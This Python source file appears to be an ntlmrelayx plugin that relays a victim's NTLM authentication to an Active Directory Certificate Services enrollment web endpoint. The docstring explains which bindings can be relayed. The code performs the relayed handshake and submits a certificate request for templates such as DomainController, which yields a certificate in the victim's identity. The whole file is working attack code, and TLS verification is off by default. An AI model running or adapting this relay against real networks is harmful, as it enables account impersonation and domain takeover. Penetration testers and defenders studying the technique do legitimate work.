"""ntlmrelayx protocol client for a certificate enrollment web service (CES).

The relayed material is an NTLM negotiation. CIS/HTTP is connection-oriented:
once the Type 3 message is accepted on a TCP connection, later requests on
that same connection are authenticated without another Authorization header.
The relay server (impacket ``HTTPRelayServer``) hands us the victim's Type 1
and Type 3, the challenge in between comes from the CES; this class performs
those steps with the *WSTEP request body* instead of a GET, so the
authentication is spent on the enrollment endpoint itself and the successful
POST already returns the issued certificate or the denial.

Which CES bindings are relayable:

* ``<CA>_CES_Kerberos/service.svc/CES``: IIS offers ``Negotiate`` only. A
  relayed NTLM Type 1 is not accepted (the endpoint wants a Kerberos token),
  so this binding is not NTLM-relayable. It is also why a "Kerberos only" CES
  is not automatically safe from relay: the CEP can still be NTLM and point
  clients at a username/password CES.
* ``<CA>_CES_UsernamePassword/service.svc/CES``: IIS offers NTLM (and Basic
  when enabled). This is the relayable one.
* ``<CA>_CES_Certificate/service.svc/CES``: client certificate auth. Nothing
  to relay; the certificate is the authenticator.

The template must be known before the handshake because the PKCS#10 (and its
MS-WCCE template extension) is the POST body. The relay target is one URL, so
one template per run: ``--template DomainController`` for a DC, ``Machine`` for
a member host, ``User`` for a user account.
"""

from __future__ import annotations

import base64
import os
import re

from impacket import LOG
from impacket.examples.ntlmrelayx.clients.httprelayclient import HTTPRelayClient
from impacket.ntlm import NTLMAuthChallenge
from impacket.nt_errors import STATUS_ACCESS_DENIED, STATUS_SUCCESS

from cesmap import csr, wstep
from cesmap.soap import soap_content_type

PROTOCOL_CLIENT_CLASSES = ["CESRelayClient", "CESHTTPSRelayClient"]

_DEFAULT_TEMPLATES = ("Machine", "DomainController", "User")


class CESRelayBase(HTTPRelayClient):
    """Shared WSTEP-over-NTLM handshake."""

    PLUGIN_NAME = "CES"
    default_port = 443
    use_tls = True

    def __init__(self, serverConfig, target, targetPort=None, extendedSecurity=True):
        port = targetPort or self.default_port
        HTTPRelayClient.__init__(self, serverConfig, target, port, extendedSecurity)
        self.template = getattr(serverConfig, "template", None) or "Machine"
        self.key = None
        self.csr = None
        self.rst_body = None
        self.rst_action = None
        self.laststatus = None
        self.lastheaders = {}
        self.auth_offered: list[str] = []

    def _prepare(self) -> None:
        if self.rst_body is not None:
            return
        self.csr = csr.build_csr(common_name=None, template_name=self.template)
        self.key = self.csr.private_key
        self.rst_body, self.rst_action = wstep.build_rst(self.csr.der, self._url())
        LOG.info("CES relay: prepared PKCS#10 for template %r (%d bytes DER)" % (self.template, len(self.csr.der)))

    def _url(self) -> str:
        path = self.target.path or "/"
        if self.target.query:
            path += "?" + self.target.query
        return "%s://%s%s" % (self.target.scheme, self.target.netloc, path)

    def _headers(self, authorization: str | None = None) -> dict[str, str]:
        headers = {
            "User-Agent": "MSRPC",
            "Accept": "application/soap+xml, text/xml, */*",
            "Content-Type": soap_content_type(self.rst_action or ""),
            "Connection": "keep-alive",
        }
        if authorization:
            headers["Authorization"] = authorization
        return headers

    def _post(self, authorization: str | None = None):
        self._prepare()
        payload = self.rst_body.encode("utf-8")
        self.session.request("POST", self.path, body=payload, headers=self._headers(authorization))
        response = self.session.getresponse()
        body = response.read()
        return response, body

    def _offered(self, response) -> list[str]:
        values = response.headers.get_all("WWW-Authenticate") or []
        schemes: list[str] = []
        for value in values:
            for part in str(value).split(","):
                scheme = part.strip().split(" ")[0]
                if scheme and scheme not in schemes:
                    schemes.append(scheme)
        return schemes

    def sendNegotiate(self, negotiateMessage):
        response, body = self._post()
        self.auth_offered = self._offered(response)
        if response.status != 401:
            LOG.info("CES relay: endpoint answered %d without a challenge (offered: %s)"
                     % (response.status, ", ".join(self.auth_offered) or "none"))
            if not self.serverConfig.isADCSAttack:
                return False
        if "NTLM" not in self.auth_offered:
            if "Negotiate" in self.auth_offered:
                LOG.error(
                    "CES relay: endpoint offers Negotiate only (%s). A Kerberos-only CES is not "
                    "NTLM-relayable." % self._url()
                )
            else:
                LOG.error(
                    "CES relay: endpoint offers no NTLM (offered: %s)"
                    % (", ".join(self.auth_offered) or "none")
                )
            return False
        self.authenticationMethod = "NTLM"
        token = base64.b64encode(_raw(negotiateMessage)).decode()
        response, body = self._post("NTLM " + token)
        if response.status != 401:
            LOG.error("CES relay: expected a Type 2 challenge, got %d" % response.status)
            return False
        challenge = _challenge_from(response)
        if challenge is None:
            LOG.error("CES relay: no NTLM Type 2 in the WWW-Authenticate header")
            return False
        self.serverChallenge = challenge
        return challenge

    def sendAuth(self, authenticateMessageBlob, serverChallenge=None):
        token = _unwrap_spnego(authenticateMessageBlob)
        response, body = self._post("NTLM " + base64.b64encode(token).decode())
        self.laststatus = response.status
        self.lastheaders = {key: value for key, value in response.getheaders()}
        if response.status == 401:
            self.lastresult = body.decode("utf-8", "replace")
            return None, STATUS_ACCESS_DENIED
        LOG.info("CES relay: enrollment endpoint returned %d, treating as authenticated" % response.status)
        self.lastresult = body.decode("utf-8", "replace")
        return None, STATUS_SUCCESS

    def keepAlive(self):
        # The authenticated connection must stay open until the attack thread
        # has consumed lastresult; a HEAD for favicon would break IIS state.
        return

    def killConnection(self):
        if self.session is not None:
            try:
                self.session.close()
            except Exception:
                pass
            self.session = None


class CESRelayClient(CESRelayBase):
    PLUGIN_NAME = "CESHTTP"
    default_port = 80
    use_tls = False

    def initConnection(self):
        from http.client import HTTPConnection

        self.lastresult = None
        self.path = self.target.path or "/"
        self.query = self.target.query
        self.session = HTTPConnection(self.targetHost, self.targetPort, timeout=60)
        return True


class CESHTTPSRelayClient(CESRelayBase):
    PLUGIN_NAME = "CESHTTPS"
    default_port = 443
    use_tls = True

    def initConnection(self):
        import ssl
        from http.client import HTTPSConnection

        self.lastresult = None
        self.path = self.target.path or "/"
        self.query = self.target.query
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        if os.environ.get("CESRELAY_VERIFY", "") in ("1", "true", "yes"):
            context.check_hostname = True
            context.verify_mode = ssl.CERT_REQUIRED
        else:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        self.session = HTTPSConnection(self.targetHost, self.targetPort, timeout=60, context=context)
        return True


def _raw(message) -> bytes:
    if hasattr(message, "getData"):
        return message.getData()
    return bytes(message)


def _unwrap_spnego(blob: bytes) -> bytes:
    from impacket.spnego import SPNEGO_NegTokenResp

    if blob and blob[0] == SPNEGO_NegTokenResp.SPNEGO_NEG_TOKEN_RESP:
        return SPNEGO_NegTokenResp(blob)["ResponseToken"]
    return blob


def _challenge_from(response):
    www = " ".join(response.headers.get_all("WWW-Authenticate") or [])
    match = re.search(r"(?:NTLM|Negotiate)\s+([A-Za-z0-9+/=]+)", www)
    if not match:
        return None
    try:
        challenge = NTLMAuthChallenge()
        challenge.fromString(base64.b64decode(match.group(1)))
        return challenge
    except Exception:
        return None
